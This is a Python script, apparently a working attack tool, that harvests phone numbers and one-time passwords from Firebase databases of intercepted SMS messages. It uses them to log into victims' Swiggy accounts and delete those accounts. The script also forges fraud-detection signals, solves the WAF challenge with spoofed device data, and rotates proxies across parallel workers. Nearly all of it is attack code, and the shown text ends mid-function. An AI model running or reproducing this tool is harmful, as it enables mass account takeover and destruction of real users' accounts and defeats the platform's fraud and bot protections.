#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════╗
║   SWIGGY AUTO DELETE v2 — Firebase + Proxy + Workers   ║
║   WAF bypass • Fraud data • Auto OTP • Delete Account  ║
║   Proxy support (http/socks5) • JSON output            ║
╚══════════════════════════════════════════════════════════╝

Install:  pip install requests colorama
Run:      python swiggy_auto_delete.py
"""

import os, sys, json, uuid, random, re, time, hashlib
import base64, datetime, threading, logging
from dataclasses import dataclass, field
from typing import Dict, Any, Optional, List, Tuple
from collections import Counter
from concurrent.futures import ThreadPoolExecutor, as_completed
import urllib.parse
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

try:
    from colorama import init, Fore, Style
    init(autoreset=True)
except ImportError:
    class Fore:
        GREEN=RED=YELLOW=CYAN=MAGENTA=WHITE=RESET=""
    class Style:
        BRIGHT=RESET_ALL=""

# ════════════════════════════════════════════════════
#  ★  CONFIG — yahan bharo  ★
# ════════════════════════════════════════════════════

PANELS_FILE   = "l.txt"        # Firebase URLs (ek line = ek URL)
PROXY_FILE    = "proxies.txt"  # Proxy list (optional, ek line = ek proxy)
WORKERS       = 10             # Parallel workers
OTP_ATTEMPTS  = 8              # Firebase poll attempts
OTP_INTERVAL  = 3              # Seconds between polls
OUTPUT_FILE   = "swiggy_deleted.txt"
SIGNUP_NAME   = "Rahul Sharma"  # Default name for new signup (optional)

# Swiggy API
SWIGGY_MAPI_URL    = "https://www.swiggy.com/mapi"
SWIGGY_PROFILE_URL = "https://profile.swiggy.com"
SWIGGY_FRAUD_URL   = "https://fna.swiggy.com/api/fraudnabuse/v1/entity"
WAF_BASE_URL       = "https://b67f7794189c.edge.sdk.awswaf.com"
WAF_ID             = "b67f7794189c"

APP_VERSION      = "4.109.1"
APP_VERSION_CODE = "1756"
DEVICE_MODEL     = "Pixel 9a"
DEVICE_MAKE      = "Google"
OS_VERSION       = "15"
PL_VERSION       = "134"
FAW_FLAGS        = "1354"

FAKE_NAMES = [
    "Rahul Sharma","Priya Singh","Amit Kumar","Neha Gupta",
    "Rohit Verma","Pooja Mishra","Suresh Patel","Anjali Rao",
    "Vikram Nair","Kavita Joshi","Deepak Tiwari","Sunita Pandey",
    "Rajesh Yadav","Meena Agarwal","Ashok Mehta","Sanjay Dubey",
    "Vishal Tiwari","Ritu Chaudhary","Ajay Pandey","Nisha Gupta",
]

# ════════════════════════════════════════════════════
#  GLOBALS
# ════════════════════════════════════════════════════
_print_lock = threading.Lock()
_save_lock  = threading.Lock()
_proxy_lock = threading.Lock()

stats = {"success": 0, "fail": 0, "no_otp": 0, "total": 0}
_stats_lock = threading.Lock()

logging.basicConfig(level=logging.WARNING)

def p(color, msg):
    with _print_lock:
        print(color + msg + Fore.RESET)

def inc(key, n=1):
    with _stats_lock:
        stats[key] += n

# ════════════════════════════════════════════════════
#  PROXY SYSTEM
# ════════════════════════════════════════════════════
_proxies: List[str] = []
_proxy_assign: Dict[str, str] = {}  # phone -> proxy

def load_proxies() -> None:
    """Load proxies from PROXY_FILE into memory."""
    global _proxies
    if not os.path.exists(PROXY_FILE):
        return
    with open(PROXY_FILE, encoding="utf-8") as f:
        lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]
    parsed = []
    for line in lines:
        pr = _parse_proxy(line)
        if pr:
            parsed.append(pr)
    with _proxy_lock:
        _proxies = parsed
    p(Fore.CYAN, f"[PROXY] {len(_proxies)} proxies loaded.")

def _parse_proxy(raw: str) -> Optional[str]:
    """
    Parse proxy in formats:
      http://user:pass@host:port
      socks5://host:port
      host:port
      host:port:user:pass
    Returns full proxy URL or None.
    """
    raw = raw.strip()
    if not raw:
        return None
    if raw.startswith(("http://", "https://", "socks5://", "socks4://")):
        return raw
    # host:port[:user:pass]
    parts = raw.split(":")
    if len(parts) == 2:
        return f"http://{raw}"
    if len(parts) == 4:
        host, port, user, pw = parts
        return f"http://{user}:{pw}@{host}:{port}"
    return None

def mask_proxy(pr: str) -> str:
    """Hide password in proxy URL for display."""
    try:
        parsed = urllib.parse.urlparse(pr)
        if parsed.password:
            safe = pr.replace(f":{parsed.password}@", ":****@")
            return safe
    except Exception:
        pass
    return pr[:40] + "..."

def get_proxy_dict(phone: str) -> Optional[Dict]:
    """Get sticky proxy for a phone. Assign one if not assigned."""
    with _proxy_lock:
        if not _proxies:
            return None
        if phone not in _proxy_assign:
            _proxy_assign[phone] = random.choice(_proxies)
        pr = _proxy_assign[phone]
    return {"http": pr, "https": pr}

def proxy_add(raw: str) -> Tuple[bool, str]:
    pr = _parse_proxy(raw)
    if not pr:
        return False, f"Invalid format: {raw[:40]}"
    with _proxy_lock:
        if pr not in _proxies:
            _proxies.append(pr)
            _save_proxies()
    return True, pr

def proxy_remove(idx: int) -> Tuple[bool, str]:
    with _proxy_lock:
        if 0 <= idx < len(_proxies):
            removed = _proxies.pop(idx)
            _save_proxies()
            return True, removed
        return False, "Index out of range"

def proxy_clear():
    with _proxy_lock:
        _proxies.clear()
        _save_proxies()

def proxy_list() -> List[str]:
    with _proxy_lock:
        return list(_proxies)

def _save_proxies():
    try:
        with open(PROXY_FILE, "w", encoding="utf-8") as f:
            for pr in _proxies:
                f.write(pr + "\n")
    except Exception:
        pass

# ════════════════════════════════════════════════════
#  HELPERS
# ════════════════════════════════════════════════════
def rand_hex(n): return ''.join(random.choices('0123456789abcdef', k=n))
def rand_uuid(): return str(uuid.uuid4())
def rand_ip():   return f"10.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

PHONE_RE = re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b")

def _clean_phone(raw: str) -> Optional[str]:
    if not raw:
        return None
    m = PHONE_RE.search(str(raw).strip())
    return m.group(1) if m else None

# ════════════════════════════════════════════════════
#  FIREBASE HELPERS
# ════════════════════════════════════════════════════
def parse_firebase_link(link: str) -> Optional[str]:
    link = link.strip()
    if not link: return None
    if link.startswith("https://") and (
        "firebaseio.com" in link or "firebasedatabase.app" in link
    ):
        return link.rstrip("/") + "/"
    parsed = urllib.parse.urlparse(link)
    qs     = urllib.parse.parse_qs(parsed.query)
    s_enc  = qs.get("s", [None])[0]
    if not s_enc: return None
    s_enc += "=" * ((4 - len(s_enc) % 4) % 4)
    try:
        decoded = base64.b64decode(s_enc).decode("utf-8").split("|")[0].strip()
        return decoded.rstrip("/") + "/"
    except Exception:
        return None

def _is_online(d) -> bool:
    if not isinstance(d, dict): return False
    for k in ("status","state","online","isOnline","connected","isConnected"):
        v = d.get(k)
        if v is True or v == 1: return True
        if isinstance(v, str) and v.lower() in {"true","online","connected","active","ready"}: return True
    return False

def extract_phone(msgs: dict) -> Optional[str]:
    c = Counter()
    for m in (msgs or {}).values():
        if not isinstance(m, dict): continue
        body = str(m.get("body") or m.get("message") or m.get("text") or "")
        for num in PHONE_RE.findall(body): c[num] += 1
    return c.most_common(1)[0][0] if c else None

def extract_otp_from_msgs(msgs: dict, after_ms: int) -> str:
    if not isinstance(msgs, dict): return ""
    for mid in reversed(list(msgs.keys())):
        msg = msgs[mid]
        if not isinstance(msg, dict): continue
        try:
            if int(mid) < (after_ms - 120_000): continue
        except Exception: pass
        body = str(msg.get("body") or msg.get("message") or msg.get("text") or "")
        sender = str(msg.get("sender") or msg.get("from") or msg.get("address") or "")
        if "swiggy" in body.lower() or "swiggy" in sender.lower():
            m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
            if m: return m.group(1)
        m = re.search(r"(?<!\d)(\d{4}|\d{6})(?!\d)", body)
        if m: return m.group(1)
    return ""

_fb_sess = requests.Session()
_fb_sess.mount("https://", HTTPAdapter(
    pool_connections=100, pool_maxsize=100,
    max_retries=Retry(total=3, backoff_factor=0.4)
))

def scan_panel(url: str) -> list:
    """Scan one Firebase panel for online devices with phone numbers."""
    subpaths = ["clients", "devices", "users", "online"]
    msg_subpaths = ["messages", "sms", "inbox", "Sms", "SMS", "smsList"]
    out = []
    for sp in subpaths:
        try:
            cr = _fb_sess.get(f"{url}{sp}.json", timeout=(5, 12))
            if not cr.ok: continue
            cl = cr.json()
            if not isinstance(cl, dict) or not cl: continue
            # Try multiple message paths
            ms = {}
            for msp in msg_subpaths:
                try:
                    mr = _fb_sess.get(f"{url}{msp}.json", timeout=(5, 15))
                    if mr.ok and isinstance(mr.json(), dict):
                        ms = mr.json()
                        break
                except Exception: pass
            for cid, cdata in cl.items():
                if not _is_online(cdata): continue
                # Try per-device messages first
                msgs = ms.get(cid, {}) if isinstance(ms, dict) else {}
                if not isinstance(msgs, dict):
                    # Try fetching device messages directly
                    for msp in msg_subpaths:
                        try:
                            mr2 = _fb_sess.get(f"{url}{msp}/{cid}.json", timeout=(4, 10))
                            if mr2.ok and isinstance(mr2.json(), dict):
                                msgs = mr2.json(); break
                        except Exception: pass
                phone = extract_phone(msgs)
                if phone and len(msgs) > 2:
                    out.append({"phone": phone, "client_id": cid, "fb_url": url})
            if out: break  # Found devices, stop trying subpaths
        except Exception:
            pass
    return out

def poll_otp(fb_url: str, client_id: str, after_ms: int, label: str = "") -> str:
    """Poll Firebase for OTP. Checks multiple message subpaths."""
    subpaths = ["messages", "sms", "inbox", "Sms", "SMS", "smsList", "sms_list"]
    deadline = time.time() + (OTP_ATTEMPTS * OTP_INTERVAL)
    attempt  = 0
    while time.time() < deadline:
        time.sleep(OTP_INTERVAL)
        attempt += 1
        for sp in subpaths:
            try:
                url = f"{fb_url}{sp}/{client_id}.json"
                r = _fb_sess.get(url, timeout=(4, 10))
                if r.ok:
                    msgs = r.json()
                    if isinstance(msgs, dict):
                        otp = extract_otp_from_msgs(msgs, after_ms)
                        if otp:
                            return otp
            except Exception:
                pass
        p(Fore.YELLOW, f"    ⏳ [{label}] Poll {attempt}/{OTP_ATTEMPTS} — OTP wait...")
    return ""

# ════════════════════════════════════════════════════
#  SWIGGY SESSION
# ════════════════════════════════════════════════════
@dataclass
class SwiggySession:
    swuid:        str  = field(default_factory=lambda: rand_hex(16))
    device_seed:  str  = field(default_factory=lambda: rand_hex(16))
    auth_token:   Optional[str] = None
    is_logged_in: bool = False
    phone:        str  = ""
    user_data:    Dict = field(default_factory=dict)
    tid:          str  = ""
    sid:          str  = ""
    http:         Optional[requests.Session] = None
    cookies:      Dict = field(default_factory=dict)

    def __post_init__(self):
        self.http = self._make_http()

    def _make_http(self, proxy_dict=None):
        s = requests.Session()
        r = Retry(total=3, backoff_factor=0.5, status_forcelist=[429, 500, 502, 503, 504])
        s.mount("https://", HTTPAdapter(max_retries=r, pool_connections=5, pool_maxsize=5))
        s.headers.update(self._headers())
        if proxy_dict:
            s.proxies.update(proxy_dict)
        return s

    def _headers(self):
        return {
            "pl-version":          PL_VERSION,
            "user-agent":          "Swiggy-Android",
            "tid":                 self.tid,
            "sid":                 self.sid,
            "version-code":        APP_VERSION_CODE,
            "app-version":         APP_VERSION,
            "latitude":            "0.0",
            "longitude":           "0.0",
            "os-version":          OS_VERSION,
            "accessibility_enabled": "false",
            "swuid":               self.swuid,
            "deviceid":            self.swuid,
            "x-network-quality":   "GOOD",
            "faw-flags":           FAW_FLAGS,
            "x-app-version":       APP_VERSION,
            "x-app-origin":        "android",
            "x-device-id":         self.swuid,
            "accept-encoding":     "gzip",
            "accept":              "application/json; charset=utf-8",
            "content-type":        "application/json; charset=UTF-8",
            "accept-language":     "en-IN",
            "origin":              "https://www.swiggy.com",
            "referer":             "https://www.swiggy.com/",
        }

    def set_proxy(self, proxy_dict: Optional[Dict]):
        if proxy_dict:
            self.http.proxies.update(proxy_dict)

    def set_tid(self, tid: str, sid: str = ""):
        self.tid = tid
        self.sid = sid
        if tid: self.http.headers["tid"] = tid
        if sid: self.http.headers["sid"] = sid

    def set_auth(self, token: str):
        self.auth_token = token
        if token: self.http.headers["x-auth-token"] = token

# ════════════════════════════════════════════════════
#  WAF BYPASS
# ════════════════════════════════════════════════════
def solve_hashcash(inp: str, diff: int = 4) -> str:
    for _ in range(20000):
        sol = str(random.randint(0, 9999))
        if hashlib.sha256(f"{inp}{sol}".encode()).hexdigest().startswith('0' * diff):
            return sol
    return "0"

def do_waf(sess: SwiggySession) -> Optional[str]:
    try:
        r = sess.http.get(
            f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/inputs",
            params={"client": "android"}, timeout=15,
        )
        if r.status_code != 200: return None
        d   = r.json()
        ch  = d.get("challenge", {})
        inp = ch.get("input", "")
        hm  = ch.get("hmac", "")
        diff= ch.get("difficulty", 4)
        sol = solve_hashcash(inp, diff)

        r2 = sess.http.post(
            f"{WAF_BASE_URL}/{WAF_ID}/81993554fef1/verify",
            json={
                "challenge": {"input": inp, "hmac": hm},
                "solution": sol,
                "checksum": rand_hex(64),
                "client": "android",
                "domain": "dash.swiggy.com",
                "signals": [
                    {"name": "AndroidID",        "value": {"Present": ""}},
                    {"name": "GsfID",            "value": {"Present": ""}},
                    {"name": "ApplicationID",    "value": {"Present": "in.swiggy.android"}},
                    {"name": "IsNewDevice",      "value": {"Present": "true"}},
                    {"name": "WAFDeviceUUID",    "value": {"Present": rand_uuid()}},
                ],
                "metrics": [
                    {"name": "ChallengeExecutionTime",    "value": 100.0, "unit": "Milliseconds"},
                    {"name": "GetChallengeExecutionTime", "value": 400.0, "unit": "Milliseconds"},
                ],
            },
            timeout=15,
        )
        if r2.status_code == 200:
            token = r2.json().get("token", "")
            if token:
                sess.http.headers["x-waf-token"] = token
                return token
    except Exception as e:
        p(Fore.YELLOW, f"    [WAF] {e}")
    return None

# ════════════════════════════════════════════════════
#  FRAUD DATA
# ════════════════════════════════════════════════════
def send_fraud(sess: SwiggySession) -> bool:
    payload = {
        "entity":    "device",
        "entity_id": sess.swuid,
        "data": {
            "currentAppVersion":    APP_VERSION_CODE,
            "customerId":           "",
            "deviceMake":           DEVICE_MAKE,
            "deviceModel":          DEVICE_MODEL,
            "googlePlayIntegrity":  "",
            "installerPackageName": "com.google.android.packageinstaller",
            "ipAddress":            rand_ip(),
            "isDxAppInstalled":     "false",
            "isOTPAutoRead":        False,
            "isRooted":             False,
            "location":             json.dumps({"lat": "", "long": ""}),
            "pinLocation":          {"lat": 0.0, "long": 0.0},
            "sessionId":            "",
            "userAgent":            "Swiggy-Android",
        },
        "use_case": "tns-signal",
    }
    try:
        r = sess.http.post(SWIGGY_FRAUD_URL, json=payload, timeout=15)
        return r.status_code == 200
    except Exception:
        return False

# ════════════════════════════════════════════════════
#  OTP SEND  — correct endpoint from swiggy_bot
# ════════════════════════════════════════════════════
def sw_send_otp(sess: SwiggySession, phone: str) -> bool:
    """
    Try multiple OTP endpoints in order:
    1. mapi/auth/otp  (new — returns tid/sid)
    2. profile/api/v3/app/sms_otp (old)
    3. mapi/auth/request-otp
    """
    # Method 1 — mapi (preferred, used by swiggy_bot helpers)
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/auth/otp",
            json={"mobile": phone, "country_code": "+91"},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            sc = data.get("statusCode", -1)
            if sc == 0:
                tid = data.get("tid") or data.get("data", {}).get("tid", "")
                sid = data.get("sid") or data.get("data", {}).get("sid", "")
                if tid: sess.set_tid(tid, sid)
                p(Fore.GREEN, f"    [OTP] Sent via mapi/auth/otp ✓")
                return True
            p(Fore.YELLOW, f"    [OTP mapi] sc={sc} msg={data.get('statusMessage','')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [OTP mapi err] {e}")

    # Method 2 — profile v3
    try:
        r = sess.http.get(
            f"{SWIGGY_PROFILE_URL}/api/v3/app/sms_otp",
            params={"mobile": phone},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("statusCode") == 0:
                tid = data.get("tid", "")
                sid = data.get("sid", "")
                if tid: sess.set_tid(tid, sid)
                p(Fore.GREEN, f"    [OTP] Sent via profile/v3/sms_otp ✓")
                return True
            p(Fore.YELLOW, f"    [OTP profile] {data.get('statusMessage','?')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [OTP profile err] {e}")

    # Method 3 — mapi request-otp
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/auth/request-otp",
            json={"mobile": phone},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("statusCode") == 0:
                tid = data.get("tid") or data.get("data", {}).get("tid", "")
                sid = data.get("sid") or data.get("data", {}).get("sid", "")
                if tid: sess.set_tid(tid, sid)
                p(Fore.GREEN, f"    [OTP] Sent via mapi/request-otp ✓")
                return True
            p(Fore.YELLOW, f"    [OTP req-otp] {data.get('statusMessage','?')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [OTP req-otp err] {e}")

    p(Fore.RED, f"    [OTP SEND] All methods failed for {phone}")
    return False

# ════════════════════════════════════════════════════
#  OTP VERIFY
# ════════════════════════════════════════════════════
def sw_verify_otp(sess: SwiggySession, otp: str, phone: str) -> bool:
    """
    Try multiple verify endpoints:
    1. mapi/auth/otp-verify
    2. mapi/auth/verify-otp
    3. profile/api/v1/login/verify
    """
    # Method 1
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/auth/otp-verify",
            json={"otp": otp, "mobile": phone},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("statusCode") == 0:
                return _extract_session(sess, data, r)
            p(Fore.YELLOW, f"    [VERIFY1] sc={data.get('statusCode')} {data.get('statusMessage','')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [VERIFY1 err] {e}")

    # Method 2
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/auth/verify-otp",
            json={"otp": otp, "mobile": phone},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("statusCode") == 0:
                return _extract_session(sess, data, r)
            p(Fore.YELLOW, f"    [VERIFY2] sc={data.get('statusCode')} {data.get('statusMessage','')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [VERIFY2 err] {e}")

    # Method 3
    try:
        r = sess.http.post(
            f"{SWIGGY_PROFILE_URL}/api/v1/login/verify",
            json={"otp": otp, "mobile": phone, "tid": sess.tid},
            timeout=15,
        )
        if r.status_code == 200:
            data = r.json()
            if data.get("statusCode") == 0:
                return _extract_session(sess, data, r)
            p(Fore.YELLOW, f"    [VERIFY3] sc={data.get('statusCode')} {data.get('statusMessage','')}")
    except Exception as e:
        p(Fore.YELLOW, f"    [VERIFY3 err] {e}")

    p(Fore.RED, f"    [VERIFY] All methods failed")
    return False

def _extract_session(sess: SwiggySession, data: dict, r) -> bool:
    """Extract auth token from verify response."""
    user = data.get("data", {}) or {}
    token = (
        data.get("auth_token") or data.get("access_token") or
        data.get("token") or user.get("auth_token") or user.get("token") or
        user.get("access_token")
    )
    if not token:
        for ck in ("session", "SESSID", "JSESSIONID", "ssotoken", "_session_id"):
            if ck in r.cookies:
                token = r.cookies.get(ck)
                break
    if token:
        sess.set_auth(token)
        sess.is_logged_in = True
        sess.user_data    = user
        return True
    p(Fore.YELLOW, f"    [SESSION] No token: {str(data)[:150]}")
    return False

# ════════════════════════════════════════════════════
#  DELETE ACCOUNT
# ════════════════════════════════════════════════════
def sw_send_delete_otp(sess: SwiggySession) -> bool:
    """
    Trigger delete OTP. Try multiple endpoints.
    1. profile/api/v1/delete/user_check  (GET)
    2. profile/api/v2/delete/user_check  (GET)
    3. mapi/user/delete  (POST)
    """
    # Method 1
    try:
        r = sess.http.get(
            f"{SWIGGY_PROFILE_URL}/api/v1/delete/user_check",
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE OTP] v1: {r.status_code} {r.text[:80]}")
        if r.status_code in (200, 201):
            data = r.json() if r.text.strip() else {}
            sc = data.get("statusCode", 0)
            if sc in (0, 24):  # 24 = not registered (also OK)
                return True
            if sc == 999:
                p(Fore.RED, f"    [DELETE OTP] Session expired (sc=999)")
                return False
            return True  # Try even on unknown sc
    except Exception as e:
        p(Fore.YELLOW, f"    [DELETE OTP v1 err] {e}")

    # Method 2
    try:
        r = sess.http.get(
            f"{SWIGGY_PROFILE_URL}/api/v2/delete/user_check",
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE OTP] v2: {r.status_code} {r.text[:80]}")
        if r.status_code in (200, 201):
            return True
    except Exception as e:
        p(Fore.YELLOW, f"    [DELETE OTP v2 err] {e}")

    # Method 3
    try:
        r = sess.http.post(
            f"{SWIGGY_MAPI_URL}/user/delete",
            json={"reason": "Not interested"},
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE OTP] mapi: {r.status_code} {r.text[:80]}")
        if r.status_code in (200, 201):
            return True
    except Exception as e:
        p(Fore.YELLOW, f"    [DELETE OTP mapi err] {e}")

    return False

def sw_confirm_delete(sess: SwiggySession, otp: str) -> bool:
    """
    Confirm deletion with OTP. Try multiple endpoints.
    """
    # Method 1
    try:
        r = sess.http.post(
            f"{SWIGGY_PROFILE_URL}/api/v1/delete/user",
            json={"otp": otp},
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE CONFIRM] v1: {r.status_code} {r.text[:80]}")
        if r.status_code in (200, 201):
            data = r.json() if r.text.strip() else {}
            if data.get("statusCode", 0) in (0, 24):
                return True
    except Exception as e:
        p(Fore.YELLOW, f"    [DELETE CONFIRM v1 err] {e}")

    # Method 2
    try:
        r = sess.http.post(
            f"{SWIGGY_PROFILE_URL}/api/v2/delete/user",
            json={"otp": otp},
            timeout=15,
        )
        p(Fore.CYAN, f"    [DELETE CONFIRM] v2: {r.status_code} {r.text[:80]}")
        if r.status_code in (200, 201):
            return True
    except Exception as e:
        p(Fore.YELLOW, f"    [DELETE CONFIRM v2 err] {e}")

    return False

# ════════════════════════════════════════════════════
#  SAVE RESULT
# ════════════════════════════════════════════════════
def save_result(phone: str, status: str, detail: str = ""):
    ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    line = f"{ts} | {phone} | {status}"
    if detail: line += f" | {detail}"
    line += "\n"
    with _save_lock:
        with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
            f.write(line)

# ════════════════════════════════════════════════════
#  CORE WORKER — full flow per device
# ════════════════════════════════════════════════════
def process_device(device: dict) -> bool:
    phone     = device["phone"]
    client_id = device["client_id"]
    fb_url    = device["fb_url"]

    # Get sticky proxy for this phone
    proxy_dict = get_proxy_dict(phone)
    if proxy_dict:
        p(Fore.MAGENTA, f"\n[{phone}] Using proxy: {mask_proxy(list(proxy_dict.values())[0])}")

    p(Fore.WHITE, f"\n{'─'*54}")
    p(Fore.CYAN,  f"[START] 📱 {phone}")

    sess = SwiggySession()
    sess.set_proxy(proxy_dict)

    # ── 1. Fraud data ─────────────────────────────
    p(Fore.YELLOW, f"  [{phone}] 1️⃣  Fraud signal...")
    send_fraud(sess)  # non-fatal

    # ── 2. WAF bypass ─────────────────────────────
    p(Fore.YELLOW, f"  [{phone}] 2️⃣  WAF bypass...")
    waf = do_waf(sess)
    if waf:
        p(Fore.GREEN, f"  [{phone}] ✅ WAF: {waf[:20]}...")
    else:
        p(Fore.YELLOW, f"  [{phone}] ⚠️  WAF skip, continuing...")

    # ── 3. Send login OTP ─────────────────────────
    p(Fore.YELLOW, f"  [{phone}] 3️⃣  OTP send...")
    trigger_ms = int(time.time() * 1000)
    if not sw_send_otp(sess, phone):
        p(Fore.RED, f"  [{phone}] ❌ OTP send failed")
        save_result(phone, "FAIL", "otp_send_failed")
        inc("fail"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Login OTP sent!")

    # ── 4. Firebase poll — login OTP ──────────────
    p(Fore.YELLOW, f"  [{phone}] 4️⃣  Waiting OTP from Firebase ({OTP_ATTEMPTS*OTP_INTERVAL}s)...")
    otp = poll_otp(fb_url, client_id, trigger_ms, label=phone)
    if not otp:
        p(Fore.RED, f"  [{phone}] ❌ Login OTP not found in Firebase")
        save_result(phone, "FAIL", "login_otp_timeout")
        inc("no_otp"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Login OTP: {otp}")

    # ── 5. Verify OTP → login ──────────────────────
    p(Fore.YELLOW, f"  [{phone}] 5️⃣  Verifying OTP...")
    if not sw_verify_otp(sess, otp, phone):
        p(Fore.RED, f"  [{phone}] ❌ OTP verify failed")
        save_result(phone, "FAIL", "otp_verify_failed")
        inc("fail"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ LOGGED IN!")
    if sess.auth_token:
        p(Fore.GREEN, f"  [{phone}] 🔑 Token: {sess.auth_token[:25]}...")

    # ── 6. Send delete OTP ─────────────────────────
    p(Fore.YELLOW, f"  [{phone}] 6️⃣  Trigger delete OTP...")
    del_trigger = int(time.time() * 1000)
    if not sw_send_delete_otp(sess):
        p(Fore.RED, f"  [{phone}] ❌ Delete OTP trigger failed")
        save_result(phone, "FAIL", "delete_otp_send_failed")
        inc("fail"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Delete OTP triggered!")

    # ── 7. Firebase poll — delete OTP ─────────────
    p(Fore.YELLOW, f"  [{phone}] 7️⃣  Waiting delete OTP from Firebase ({OTP_ATTEMPTS*OTP_INTERVAL}s)...")
    del_otp = poll_otp(fb_url, client_id, del_trigger, label=f"{phone}-DEL")
    if not del_otp:
        p(Fore.RED, f"  [{phone}] ❌ Delete OTP not found in Firebase")
        save_result(phone, "FAIL", "delete_otp_timeout")
        inc("no_otp"); return False
    p(Fore.GREEN, f"  [{phone}] ✅ Delete OTP: {del_otp}")

    # ── 8. Confirm delete ──────────────────────────
    p(Fore.YELLOW, f"  [{phone}] 8️⃣  Confirming delete...")
    if sw_confirm_delete(sess, del_otp):
        p(Fore.GREEN, f"  [{phone}] ✅✅ ACCOUNT DELETED!")
        save_result(phone, "DELETED", f"del_otp={del_otp}")
        inc("success"); return True
    else:
        p(Fore.RED, f"  [{phone}] ❌ Delete confirm failed")
        save_result(phone, "FAIL", f"delete_confirm_failed|del_otp={del_otp}")
        inc("fail"); return False

# ════════════════════════════════════════════════════
#  PROXY MANAGEMENT CLI
# ════════════════════════════════════════════════════
def run_proxy_menu():
    """Interactive proxy management menu."""
    while True:
        plist = proxy_list()
        print(Fore.CYAN + "\n" + "═"*50)
        print(Fore.CYAN + "  🌐 PROXY MANAGER")
        print(Fore.CYAN + f"  Total proxies: {len(plist)}")
        print(Fore.CYAN + "═"*50)
        for i, pr in enumerate(plist, 1):
            print(Fore.WHITE + f"  {i}. {mask_proxy(pr)}")
        print(Fore.YELLOW + "\n  [a] Add proxy")
        print(Fore.YELLOW + "  [r] Remove proxy by number")
        print(Fore.YELLOW + "  [c] Clear all proxies")
        print(Fore.YELLOW + "  [q] Back to main menu")
        choice = input(Fore.WHITE + "\n  Choice: ").strip().lower()
        if choice == "a":
            raw = input("  Proxy URL (or host:port[:user:pass]): ").strip()
            ok, msg = proxy_add(raw)
            if ok:
                print(Fore.GREEN + f"  ✅ Added: {mask_proxy(msg)}")
            else:
                print(Fore.RED + f"  ❌ {msg}")
        elif choice == "r":
            try:
                idx = int(input("  Remove number: ").strip()) - 1
                ok, msg = proxy_remove(idx)
                if ok:
                    print(Fore.GREEN + f"  ✅ Removed: {mask_proxy(msg)}")
                else:
                    print(Fore.RED + f"  ❌ {msg}")
            except ValueError:
                print(Fore.RED + "  Invalid number.")
        elif choice == "c":
            proxy_clear()
            print(Fore.GREEN + "  ✅ All proxies cleared.")
        elif choice == "q":
            break

# ════════════════════════════════════════════════════
#  MAIN
# ════════════════════════════════════════════════════
def main():
    print(Fore.CYAN + "═"*56)
    print(Fore.CYAN + "  🔥 SWIGGY AUTO DELETE v2 — Firebase + Proxy")
    print(Fore.CYAN + f"  Workers     : {WORKERS}")
    print(Fore.CYAN + f"  OTP wait    : {OTP_ATTEMPTS * OTP_INTERVAL}s max")
    print(Fore.CYAN + f"  Panels file : {PANELS_FILE}")
    print(Fore.CYAN + f"  Proxy file  : {PROXY_FILE}")
    print(Fore.CYAN + f"  Output      : {OUTPUT_FILE}")
    print(Fore.CYAN + "═"*56)

    # ── Load proxies ──────────────────────────────
    load_proxies()

    # ── Main menu ─────────────────────────────────
    while True:
        print(Fore.YELLOW + "\n  [1] Run auto delete (Firebase scan)")
        print(Fore.YELLOW + "  [2] Manage proxies")
        print(Fore.YELLOW + "  [q] Quit")
        choice = input(Fore.WHITE + "\n  Choice: ").strip().lower()

        if choice == "2":
            run_proxy_menu()
            continue
        elif choice == "q":
            break
        elif choice != "1":
            continue

        # ── Load panels ───────────────────────────
        if not os.path.exists(PANELS_FILE):
            print(Fore.RED + f"\n[ERROR] '{PANELS_FILE}' nahi mila!")
            print("l.txt mein Firebase URLs daalo (ek line = ek URL)")
            continue

        with open(PANELS_FILE) as f:
            raw_lines = [l.strip() for l in f if l.strip() and not l.startswith("#")]

        fb_urls = []
        for line in raw_lines:
            url = parse_firebase_link(line)
            if url:
                fb_urls.append(url)
            else:
                print(Fore.YELLOW + f"  [SKIP] Invalid: {line[:55]}")

        if not fb_urls:
            print(Fore.RED + "[ERROR] Koi valid Firebase URL nahi mili.")
            continue

        plist = proxy_list()
        print(Fore.CYAN + f"\n[INFO] {len(fb_urls)} Firebase panels | {len(plist)} proxies")

        # ── Scan panels ───────────────────────────
        print(Fore.YELLOW + f"\n[SCAN] {len(fb_urls)} panels scan ho rahi hain...")
        t0 = time.time()

        all_devices, seen = [], set()
        with ThreadPoolExecutor(max_workers=min(50, len(fb_urls))) as ex:
            futs = {ex.submit(scan_panel, u): u for u in fb_urls}
            for fut in as_completed(futs):
                try:
                    for d in fut.result():
                        if d["phone"] not in seen:
                            seen.add(d["phone"])
                            all_devices.append(d)
                except Exception:
                    pass

        t1 = time.time()
        print(Fore.GREEN + f"[SCAN] Done in {t1-t0:.1f}s — {len(all_devices)} unique phones mila")

        if not all_devices:
